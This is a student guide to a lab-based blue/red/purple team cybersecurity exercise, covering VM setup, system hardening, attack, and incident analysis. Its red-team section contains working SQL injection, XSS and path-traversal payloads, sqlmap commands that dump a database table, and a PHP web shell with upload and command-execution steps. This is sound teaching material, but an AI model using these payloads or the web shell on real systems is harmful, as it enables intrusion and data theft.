# GETTING STARTED GUIDE

## Blue Team / Red Team / Purple Team Exercise

This guide will help you get started with the comprehensive cybersecurity exercise.

---

## Table of Contents
1. Project Overview
2. System Requirements
3. Installation Steps
4. Phase 1: Blue Team Setup
5. Phase 2: Red Team Execution
6. Phase 3: Purple Team Analysis
7. FAQ and Troubleshooting

---

## 1. Project Overview

### What is This Project?

This is a complete cybersecurity exercise that simulates real-world attack and defense scenarios. You will:

1. **Blue Team Phase**: Design and secure a system
2. **Red Team Phase**: Attack a classmate's system
3. **Purple Team Phase**: Analyze and improve security

### Project Duration

- **Phase 1 (Blue Team)**: 1-2 weeks
- **Phase 2 (Red Team)**: 1 week
- **Phase 3 (Purple Team)**: 1-2 weeks
- **Total**: 3-5 weeks

### Team Structure

Each team works in 2-4 person groups:
- Perform all three phases
- Switch roles between phases
- Defend your system, attack others', analyze everything

---

## 2. System Requirements

### Hardware Requirements
- **Processor**: Intel i5/AMD Ryzen 5 or better
- **RAM**: 8GB minimum (16GB recommended)
- **Disk**: 20GB free space per VM
- **Network**: Isolated network or VM-based lab

### Software Requirements
- **OS**: Ubuntu 20.04 LTS (or similar Linux)
- **Virtualization**: VMware, VirtualBox, or Hyper-V
- **Tools**: 
  - Bash shell
  - Python 3.7+
  - OpenSSL
  - Git (for version control)

### Network Setup
- **Network Isolation**: Create separate network segment for lab
- **No External Access**: Keep lab isolated from internet
- **Documentation**: Record all IP addresses and network configuration

### Access and Permissions
- Root/sudo access required for system hardening
- Administrative access to virtualization platform
- Proper authorization before testing any systems

---

## 3. Installation Steps

### Step 1: Prepare the Environment

#### 3.1.1 Create Lab Directory
```bash
mkdir -p ~/cybersecurity-lab/Project-BlueRedPurpleTeam
cd ~/cybersecurity-lab/Project-BlueRedPurpleTeam
```

#### 3.1.2 Create Virtual Machines

**For Blue Team Target System**:
```
VM Name: ubuntu-blue-team-target
OS: Ubuntu 20.04 LTS
CPU: 2 cores
RAM: 4GB
Disk: 20GB
Network: Bridged (or isolated network)
IP: 192.168.1.10 (configure static)
```

**For Red Team Attack System**:
```
VM Name: ubuntu-red-team-attacker
OS: Ubuntu 20.04 LTS
CPU: 2 cores
RAM: 4GB
Disk: 20GB
Network: Bridged (or isolated network)
IP: 192.168.1.20 (configure static)
```

### Step 2: Download Project Files

```bash
# Clone or extract project files
unzip Project-BlueRedPurpleTeam.zip

# Verify directory structure
ls -la
```

Expected output:
```
total 32
drwxr-xr-x  5 user user  4096 Dec  6 14:00 .
drwxr-xr-x  3 user user  4096 Dec  6 14:00 ..
-rw-r--r--  1 user user  5234 Dec  6 14:00 README.md
drwxr-xr-x  3 user user  4096 Dec  6 14:00 Phase1-BlueTeam
drwxr-xr-x  3 user user  4096 Dec  6 14:00 Phase2-RedTeam
drwxr-xr-x  3 user user  4096 Dec  6 14:00 Phase3-PurpleTeam
drwxr-xr-x  3 user user  4096 Dec  6 14:00 Scripts
drwxr-xr-x  2 user user  4096 Dec  6 14:00 Logs
```

### Step 3: Initial System Setup

#### 3.3.1 Update System Packages
```bash
sudo apt-get update
sudo apt-get upgrade -y
```

#### 3.3.2 Install Required Tools
```bash
sudo apt-get install -y \
    python3 \
    python3-pip \
    curl \
    wget \
    git \
    nmap \
    net-tools \
    openssh-server \
    openssh-client
```

#### 3.3.3 Create Project Directories
```bash
mkdir -p ~/cybersecurity-lab/logs
mkdir -p ~/cybersecurity-lab/evidence
mkdir -p ~/cybersecurity-lab/backups
```

---

## 4. Phase 1: Blue Team Setup

### Overview
Build and secure your target system according to the security requirements.

### Step 1: Review Documentation

#### 4.1.1 Read System Design Document
```bash
cat Phase1-BlueTeam/01_SYSTEM_DESIGN_AND_DOCUMENTATION.md
```

**Key Points to Understand**:
- Asset inventory and classification
- Network architecture
- Operating system stack
- Security controls overview

#### 4.1.2 Read Risk Assessment
```bash
cat Phase1-BlueTeam/02_RISK_ASSESSMENT_PLAN.md
```

**Key Points to Understand**:
- CIA triad classifications
- Threat identification
- Vulnerability matrix
- Risk calculations
- Residual risk

### Step 2: Implement Security Controls

#### 4.2.1 Make Hardening Script Executable
```bash
chmod +x Scripts/01_system_hardening.sh
```

#### 4.2.2 Review Script Contents (Important!)
```bash
head -100 Scripts/01_system_hardening.sh
# Review entire script before running
```

#### 4.2.3 Run Hardening Script
```bash
sudo bash Scripts/01_system_hardening.sh
```

**Script will**:
- Update system packages
- Install security tools
- Configure firewall (UFW)
- Harden SSH
- Implement password policies
- Setup logging
- Configure intrusion prevention
- Apply kernel hardening

**Duration**: 15-20 minutes

#### 4.2.4 Verify Security Controls

```bash
# Check UFW firewall status
sudo ufw status

# Expected output:
# Status: active
# To                         Action      From
# --                         ------      ----
# 22/tcp                     ALLOW       Anywhere
# 80/tcp                     ALLOW       Anywhere
# 443/tcp                    ALLOW       Anywhere
# ...
```

```bash
# Check Fail2Ban status
sudo systemctl status fail2ban

# Expected output:
# ● fail2ban.service - Fail2Ban intrusion prevention software
#   Loaded: loaded (/lib/systemd/system/fail2ban.service; enabled)
#   Active: active (running)
```

```bash
# Check audit daemon
sudo systemctl status auditd

# Expected output:
# ● auditd.service - Audit daemon
#   Loaded: loaded (/lib/systemd/system/auditd.service; enabled)
#   Active: active (running)
```

### Step 3: Document Your System

#### 4.3.1 Create System Inventory
```bash
# Document installed packages
dpkg -l > ~/cybersecurity-lab/logs/packages_installed.txt

# Document running services
systemctl list-units --type service --all > ~/cybersecurity-lab/logs/services.txt

# Document network configuration
ip addr show > ~/cybersecurity-lab/logs/network_config.txt
```

#### 4.3.2 Create Security Baseline
```bash
# Create file checksum database
sudo find /etc /usr/bin /usr/sbin -type f -exec sha256sum {} \; > ~/cybersecurity-lab/backups/baseline_checksums.txt

# Create list of security configurations
sudo cp /etc/ssh/sshd_config ~/cybersecurity-lab/backups/
sudo cp /etc/sysctl.conf ~/cybersecurity-lab/backups/
sudo cp -r /etc/audit/ ~/cybersecurity-lab/backups/
```

### Step 4: Create Deployment Documentation

Create file: `Phase1-BlueTeam/DEPLOYMENT_LOG.md`

```markdown
# Phase 1 - Blue Team Deployment Log

## System Information
- **Hostname**: [Your hostname]
- **IP Address**: [Your IP]
- **OS**: Ubuntu 20.04 LTS
- **Date**: [Date deployed]

## Security Controls Implemented
- [x] Firewall (UFW)
- [x] SSH Hardening
- [x] Password Policy
- [x] Audit Logging
- [x] Intrusion Prevention
- [x] Kernel Hardening

## Configuration Details
- **SSH Port**: 22
- **Firewall Rules**: [Number] rules active
- **Logging**: Centralized to /var/log/syslog
- **Database**: MySQL on localhost

## Baseline Information
- **Services Running**: [Number]
- **Open Ports**: 22, 80, 443
- **Users**: [List non-system users]

## Next Steps (Phase 2)
- Wait for Red Team attack
- Monitor logs actively
- Document any anomalies
```

### Checklist: Phase 1 Completion

- [ ] System design documentation reviewed
- [ ] Risk assessment document completed
- [ ] Hardening script executed successfully
- [ ] All security controls verified
- [ ] System baseline created
- [ ] Documentation completed
- [ ] System ready for attack (Phase 2)

---

## 5. Phase 2: Red Team Execution

### Overview
Attack a classmate's system. Your goal is to compromise it and reach defined objectives.

### Step 1: Preparation

#### 5.1.1 Review Target System
```bash
# Get target IP from instructor
# Example: 192.168.1.10
TARGET_IP="192.168.1.10"
```

#### 5.1.2 Setup Attack Environment
```bash
# Create directory for attack logs
mkdir -p ~/attack-logs

# Install attack tools
sudo apt-get install -y \
    nmap \
    curl \
    wget \
    sqlmap \
    hashcat \
    john
```

### Step 2: Reconnaissance

#### 5.2.1 Run Automated Reconnaissance
```bash
# Make script executable
chmod +x Scripts/02_red_team_recon.py

# Run reconnaissance
python3 Scripts/02_red_team_recon.py 192.168.1.10 -o ~/attack-logs/recon_report.json
```

#### 5.2.2 Review Reconnaissance Findings
```bash
# View report
cat ~/attack-logs/recon_report.json | python3 -m json.tool
```

**Document**:
- Open ports
- Running services
- Web directories
- SSL certificates
- HTTP headers

### Step 3: Vulnerability Identification

#### 5.3.1 Manual Web Application Testing
```bash
# Test for SQL injection
curl -s "http://192.168.1.10/login.php" -d "username=admin' OR '1'='1&password=test"

# Test for XSS
curl -s "http://192.168.1.10/search.php?q=<script>alert('XSS')</script>"

# Test for directory traversal
curl -s "http://192.168.1.10/download.php?file=../../../etc/passwd"
```

#### 5.3.2 Document Findings
Create: `Phase2-RedTeam/VULNERABILITIES_FOUND.md`

```markdown
# Vulnerabilities Identified

## Critical Vulnerabilities

### 1. SQL Injection
- **Location**: /login.php
- **Parameter**: username
- **Type**: Time-based blind SQL injection
- **CVSS**: 9.8
- **Proof**: [Include screenshot/command output]

### 2. Web Shell Upload
- **Location**: /uploads/
- **Issue**: No file type validation
- **Impact**: Remote code execution

## High Severity Vulnerabilities
...

## Medium Severity Vulnerabilities
...
```

### Step 4: Exploitation

#### 5.4.1 SQL Injection Exploitation
```bash
# Use SQLMap for automated exploitation
sqlmap -u "http://192.168.1.10/login.php" \
    --data="username=admin&password=pass" \
    -p username \
    --dbs \
    -v 1
```

#### 5.4.2 Extract Data
```bash
# Dump database contents
sqlmap -u "http://192.168.1.10/login.php" \
    --data="username=admin&password=pass" \
    -p username \
    -D webapp \
    -T users \
    --dump
```

#### 5.4.3 Upload Web Shell
```bash
# Create simple PHP shell
cat > shell.php << 'EOF'
<?php
if(isset($_GET['cmd'])){
    echo '<pre>';
    system($_GET['cmd']);
    echo '</pre>';
}
?>
EOF

# Upload via vulnerable upload endpoint
curl -F "file=@shell.php" "http://192.168.1.10/upload.php"

# Execute commands
curl "http://192.168.1.10/uploads/shell.php?cmd=whoami"
```

### Step 5: Document Attack Results

Create: `Phase2-RedTeam/ATTACK_LOG.md`

```markdown
# Red Team Attack Execution Log

## Timeline
- **T+0**: Started reconnaissance (14:15 UTC)
- **T+5**: Port scan completed
- **T+10**: Web vulnerabilities identified
- **T+15**: SQL injection confirmed
- **T+20**: Database accessed
- **T+25**: Web shell deployed
- **T+30**: Privilege escalation achieved
- **T+35**: Flag retrieved

## Exploitation Details
- **Method**: SQL Injection → Web Shell → Privilege Escalation
- **Success**: Yes
- **Time to Compromise**: 35 minutes

## Proof of Compromise
[Include screenshots, flag content, etc.]

## Tools Used
- Nmap
- SQLMap
- Curl
- Custom scripts

## Data Exfiltrated
- User credentials: 10 accounts
- Customer data: 5000 records
- Financial records: 1000 entries
```

### Checklist: Phase 2 Completion

- [ ] Target system identified
- [ ] Reconnaissance completed
- [ ] Vulnerabilities documented
- [ ] Exploitation successful
- [ ] Objectives achieved
- [ ] Proof of compromise collected
- [ ] Attack log documented

---

## 6. Phase 3: Purple Team Analysis

### Overview
Analyze both Blue and Red perspectives. Create recommendations and implementation plan.

### Step 1: Incident Response

#### 6.1.1 Review Incident Response Report
The framework is provided in:
`Phase3-PurpleTeam/01_INCIDENT_RESPONSE_REPORT.md`

#### 6.1.2 Complete Incident Analysis
```bash
# Create your incident response document
cat > Phase3-PurpleTeam/YOUR_INCIDENT_RESPONSE.md << 'EOF'
# Incident Response Report

## Incident Summary
- **Date Detected**: [Date]
- **Date Contained**: [Date]
- **Date Resolved**: [Date]

## Attack Summary
[Describe the attack that occurred]

## Detection Evidence
[Include log entries, alerts, etc.]

## Impact Assessment
[Describe impact on CIA triad]

## Containment Steps
[List steps taken to stop the attack]

## Recovery Steps
[List steps taken to restore service]

## Lessons Learned
[What was learned from this incident]

## Recommendations
[How to prevent similar attacks]
EOF
```

### Step 2: Risk Assessment Validation

#### 6.2.1 Compare Predictions to Reality
```bash
# Create comparison document
cat > Phase3-PurpleTeam/RISK_ASSESSMENT_VALIDATION.md << 'EOF'
# Risk Assessment vs. Actual Attack

## Predicted vs. Actual

| Risk | Predicted | Actual | Match |
|------|-----------|--------|-------|
| SQL Injection | High | Exploited | ✓ |
| Brute Force SSH | Medium | Attempted | ✓ |
| Privilege Escalation | Medium | Exploited | ✓ |
| File Upload | Not Predicted | Exploited | ✗ |

## Analysis
[Explain discrepancies]

## Lessons
[Key lessons from the comparison]
EOF
```

### Step 3: Recommendations Development

Review: `Phase3-PurpleTeam/02_FINAL_ANALYSIS_AND_RECOMMENDATIONS.md`

#### 6.3.1 Create Implementation Roadmap
```bash
cat > Phase3-PurpleTeam/IMPLEMENTATION_ROADMAP.md << 'EOF'
# Implementation Roadmap

## Tier 1: Immediate (Week 1)

### 1. Input Validation Implementation
- Task: Add input validation to all user inputs
- Timeline: 2 days
- Owner: [Name]
- Status: [ ] Not Started

### 2. File Upload Security
- Task: Restrict file uploads, disable execution
- Timeline: 1 day
- Owner: [Name]
- Status: [ ] Not Started

### 3. Security Patches
- Task: Apply all critical patches
- Timeline: 1 day
- Owner: [Name]
- Status: [ ] Not Started

## Tier 2: Short-term (Weeks 2-4)

### 1. WAF Deployment
- Task: Deploy Web Application Firewall
- Timeline: 1 week
- Owner: [Name]
- Status: [ ] Not Started

### 2. MFA Implementation
- Task: Enable MFA for admin accounts
- Timeline: 1 week
- Owner: [Name]
- Status: [ ] Not Started

## Tier 3: Medium-term (Months 2-3)

[Continue for other tiers...]
EOF
```

### Step 4: Metrics and KPIs

#### 6.4.1 Create Metrics Dashboard
```bash
cat > Phase3-PurpleTeam/SECURITY_METRICS.md << 'EOF'
# Security Metrics and KPIs

## Pre-Incident Metrics
- CVSS Average Score: 6.2
- Patch Coverage: 87%
- MTTD: N/A
- Incidents: 0

## Post-Incident Metrics
- CVSS Average Score: 3.1 (50% reduction)
- Patch Coverage: 99.2% (12% improvement)
- MTTD Target: 5 minutes
- MTTR Target: 15 minutes

## Goals (3-month)
- CVSS < 2.0
- Patch Coverage > 99%
- MTTD < 5 min
- MTTR < 15 min
- Security Training: 100% completion
EOF
```

### Checklist: Phase 3 Completion

- [ ] Incident response report completed
- [ ] Risk assessment validation performed
- [ ] Gap analysis documented
- [ ] Recommendations created
- [ ] Implementation roadmap established
- [ ] Metrics and KPIs defined
- [ ] Final presentation prepared

---

## 7. FAQ and Troubleshooting

### Q: How do I connect to my VM?

**A**: Use SSH from your terminal:
```bash
ssh ubuntu@192.168.1.10
# or with private key
ssh -i ~/.ssh/id_rsa ubuntu@192.168.1.10
```

### Q: Hardening script failed, what do I do?

**A**: 
1. Check if running as root: `sudo bash script.sh`
2. Check internet connection: `ping 8.8.8.8`
3. Review script output for specific errors
4. Check disk space: `df -h`

### Q: Can't access web server on target

**A**:
1. Check firewall: `sudo ufw status`
2. Verify Apache running: `sudo systemctl status apache2`
3. Check port 80 is open: `sudo ufw allow 80/tcp`
4. Verify service listening: `sudo netstat -tulpn | grep 80`

### Q: SQL injection not working

**A**:
1. Verify target has SQL injection vulnerability
2. Test manually first with simple payload: `' OR '1'='1`
3. Use SQLMap: `sqlmap -u "http://target/login.php" --dbs`
4. Check web server logs for errors

### Q: Can't get root access after web shell

**A**:
1. Check available privilege escalation vectors
2. Verify kernel version: `uname -a`
3. Check for SUID binaries: `find / -perm -4000 2>/dev/null`
4. Look for sudo misconfiguration: `sudo -l`

### Q: How do I reset a compromised system?

**A**:
```bash
# Stop the affected VM
# Restore from snapshot or clean backup
# Or reinstall Ubuntu and run hardening script again
```

### Q: Where do I find the "flag"?

**A**: The flag location is set by the Blue Team. It's typically:
- `/root/FLAG.txt`
- `/var/www/html/secret/FLAG.php`
- Database table called `flags`

Check the Phase 1 documentation for exact location.

---

## Additional Resources

### Documentation
- Phase 1: `Phase1-BlueTeam/` directory
- Phase 2: `Phase2-RedTeam/` directory
- Phase 3: `Phase3-PurpleTeam/` directory

### Scripts
- Hardening: `Scripts/01_system_hardening.sh`
- Reconnaissance: `Scripts/02_red_team_recon.py`
- Education: `Scripts/03_sql_injection_education.py`

### External Resources
- NIST Cybersecurity Framework: https://www.nist.gov/cyberframework
- MITRE ATT&CK: https://attack.mitre.org
- OWASP Top 10: https://owasp.org/www-project-top-ten/

---

## Support

**For questions or issues**:
1. Check this guide first
2. Review relevant phase documentation
3. Consult with team members
4. Ask instructor during office hours
5. Email: [instructor@email.com]

---

**Good luck with your Blue Team / Red Team / Purple Team exercise! 🔒**

Remember: Security is everyone's responsibility. Practice ethical hacking, document everything, and always learn from both successes and failures.
